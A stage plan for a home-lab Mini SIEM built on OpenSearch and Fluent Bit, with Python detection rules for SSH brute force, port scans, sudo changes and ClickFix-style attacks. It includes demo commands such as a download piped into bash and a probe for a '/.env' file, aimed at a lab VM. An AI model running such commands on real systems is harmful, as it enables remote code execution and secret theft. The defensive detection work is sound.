# Mini SIEM: Stage Plan

The Mini SIEM is built in 10 stages, 0 to 9, one at a time. Each stage ends with a check
you can run yourself before moving on. Full design: [PROJECT_SPEC.md](../PROJECT_SPEC.md).
How to run and verify finished stages: [README.md](../README.md).

## Overview

| #   | Stage                  | Main pieces                               | Status  |
| --- | ---------------------- | ----------------------------------------- | ------- |
| 0   | Setup                  | Docker + Compose, Git, `vm.max_map_count` | ✅ done |
| 1   | Storage                | OpenSearch + Dashboards 3.8.0             | ✅ done |
| 2   | Ingestion              | Fluent Bit 5.1.3 shipping host logs       | ✅ done |
| 3   | Parsing                | Parsers, Lua normalizer, index template   | ✅ done |
| 4   | Lab                    | KVM Ubuntu VM, SSH, UFW, forwarding       | ✅ done |
| 5   | Detection              | Python detector, rules R001–R010, ATT&CK  | ✅ done |
| 6   | Enrichment             | GeoIP, threat-intel blocklist, R010       | ✅ done |
| 7   | Dashboard              | SOC console: incidents, ATT&CK, metrics   | ✅ done |
| 8   | Notifications + triage | triage done; Telegram/email next          | ⬜ next |
| 9   | Demo + docs            | Attack demo script, README                | ✅ done |
| +   | Correlation            | Alerts grouped into incidents             | ✅ done |
| +   | Security               | TLS, service accounts, login, audit log   | ✅ done |

```
Log sources (Pop!_OS host + Ubuntu Server VM)
      │
      ▼
Fluent Bit  ──►  OpenSearch  ◄──  Detection engine (Python)
(collect +       (store +          reads events, writes alerts
 parse)           search)
                    ▲
                    │
             Dashboard API (FastAPI)  ──►  Browser dashboard
```

## Stage details

### Stage 0 — Setup ✅

- **Goal:** host prerequisites every later stage depends on.
- **Built:** Docker Engine + Compose v2 from Docker's official apt repo, Git repo,
  `vm.max_map_count` ≥ 262144 persisted (Pop!_OS already sets 2147483642).
- **Done when:** `docker run hello-world` works; repo initialized.

### Stage 1 — Storage ✅

- **Goal:** somewhere to store and search events.
- **Built:** `docker-compose.yml` with OpenSearch (single node, 1 GiB heap from `.env`)
  and OpenSearch Dashboards. Both bound to `127.0.0.1`; security plugin disabled (dev only).
- **Done when:** `./scripts/oscurl /` returns cluster info; Dashboards opens at
  `localhost:5601`.

### Stage 2 — Ingestion ✅

- **Goal:** get real host log lines into OpenSearch.
- **Built:** Fluent Bit container with a read-only mount of `/var/log`, tailing
  `/var/log/auth.log` (it exists on this machine, so no `systemd` input needed), output to
  daily `logs-YYYY.MM.DD` indices. Config in `fluent-bit/fluent-bit.conf`.
- **Done when:** raw host log lines are visible in OpenSearch.

### Stage 3 — Parsing ✅

- **Goal:** turn raw lines into structured, filterable fields.
- **Built:** `fluent-bit/parsers.conf` (regex parsers for sshd, sudo, useradd/usermod,
  UFW) and an index template in `opensearch/index-templates/` mapping the normalized
  fields: `@timestamp`, `host.name`, `event.source`, `event.category`, `event.action`,
  `event.outcome`, `user.name`, `source.ip` (type `ip`), `source.port`,
  `destination.port`, `message`. Also: take `@timestamp` from the log line instead of
  read time, and set replicas to 0 so single-node indices are green.
- **Done when:** you can filter events by `source.ip`, `user.name` and `event.outcome`
  in Dashboards.

### Stage 4 — Lab ✅

- **Goal:** a safe target to attack for the demo.
- **Built:** Ubuntu Server VM on KVM (virt-manager) with SSH, UFW logging on, and native
  Fluent Bit forwarding to the host's Fluent Bit over the `forward` protocol. Setup steps
  in `lab/vm-setup.md`.
- **Done when:** Nmap/Hydra from the host against the VM creates parsed events.
- **Attack tools only ever target this lab VM.**

### Stage 5 — Detection ✅

- **Goal:** raise alerts automatically.
- **Built:** `detector/` Python service (Docker container). One YAML rule per file in
  `detector/rules/` (id, name, description, severity, condition, window, threshold, dedup
  period). Runs every 30 s (configurable), dedups same rule + source, logs what it did,
  writes to the `alerts` index. Rules R001–R007 (see below).
- **Done when:** brute-force and port-scan attempts create alerts automatically.

### Stage 6 — Enrichment ✅

- **Goal:** add context to events.
- **Built:** GeoIP lookup from the free DB-IP Lite database (`source.geo.country_name`),
  the FireHOL level1 blocklist plus a local list (`threat.intel.*`), and rule R010.
  Done in the detector on alerts ([detector/intel.py](../detector/intel.py)).
- **Done when:** events show a country; blocklisted IPs are flagged.

### Stage 7 — Dashboard ✅

- **Goal:** the custom web UI for the demo.
- **Built:** `dashboard/` FastAPI app (API + serves static HTML/CSS/JS with Chart.js).
  Panels: event volume over time (15m / 1h / 24h / 7d), failed vs successful logins,
  top source IPs, top targeted users, alerts by severity, recent alerts, searchable event
  table, alert detail view with related events. Auto-refresh every 10–30 s.
- **Done when:** all "must have" panels work against live data.

### Stage 8 — Notifications + triage ⬜ next

- **Goal:** get told about serious alerts and track their handling.
- **Built:** notifiers in `detector/notifiers/` (Telegram bot or SMTP email) for high and
  critical alerts; acknowledge/close buttons in the dashboard updating `status`
  (new → acknowledged → closed). Secrets live in `.env` only.
- **Done when:** a brute-force attempt sends a notification; alert status changes persist.

### Stage 9 — Demo + docs ⬜

- **Goal:** a reproducible end-to-end demo.
- **Built:** one-command attack demo script in `lab/attacks/`, final README,
  architecture and report notes in `docs/report-notes.md`.
- **Done when:** fresh clone + `docker compose up` + demo script shows the full flow.

## Detection rules

| ID   | Rule                       | Logic                                       | Severity | Stage |
| ---- | -------------------------- | ------------------------------------------- | -------- | ----- |
| R001 | SSH brute force            | ≥10 failed SSH logins from one IP in 2 min  | high     | 5     |
| R002 | Brute force then success   | R001, then a success from same IP in 10 min | critical | 5     |
| R003 | Port scan                  | ≥20 blocked ports from one IP in 1 min      | medium   | 5     |
| R004 | New user created           | any `user_created` event                    | medium   | 5     |
| R005 | User added to sudo         | sudo/admin group change                     | high     | 5     |
| R006 | Root login via SSH         | successful SSH login as `root`              | high     | 5     |
| R007 | Off-hours login            | login outside business hours                | low      | 5     |
| R008 | Suspicious URL requested   | request to sensitive path (nginx)           | medium   | extra |
| R009 | ClickFix download-and-exec | download piped into a shell                 | high     | extra |
| R010 | Traffic from known-bad IP  | source IP on threat-intel blocklist         | high     | 6     |

## Added rules (beyond the base set)

R008 and R009 are extra detections added after the core stages, each needing a new
log source on the lab VM:

- **R008 Suspicious URL** — nginx access log (new `vm.nginx` input), parsed into
  `url.path`, `http.*`, `user_agent.original`. Matches sensitive paths and scan
  patterns via wildcard rules. Demo: `curl http://192.168.122.15/.env`.
- **R009 ClickFix** — interactive shell commands logged to syslog by an
  `/etc/profile.d` hook (tag `execsnoop`), parsed into `process.command_line`.
  Matches download-and-execute patterns (`curl … | bash`) via regex rules. Demo:
  run `curl http://x | bash` on the VM.

The detector's `match` engine gained wildcard/regex support (`any_wildcard`,
`any_regexp`) to drive these. The original spec's known-bad-IP rule became R010
when Stage 6 (enrichment) was built.

## Notes and risks

- **Keep Docker Desktop closed.** It runs its own VM, so a `/var/log` bind mount would
  read the VM's logs instead of the host's and Stage 2 would silently collect nothing.
  Check with `docker context ls`; the `*` must be on `default`.
- **Disk space before Stage 4.** The root filesystem has about 29 GB free; an Ubuntu
  Server VM needs 15–20 GB. Free space first or give the VM a small disk.
- **Security plugin is off (dev only).** Safe only because every port binds to
  `127.0.0.1`. Never publish OpenSearch ports on `0.0.0.0`.
- **Memory.** OpenSearch uses about 1.7 GiB, Dashboards about 0.4 GiB, out of 15 GiB.
  Raise the heap in `.env` only if the OpenSearch logs show heap pressure.
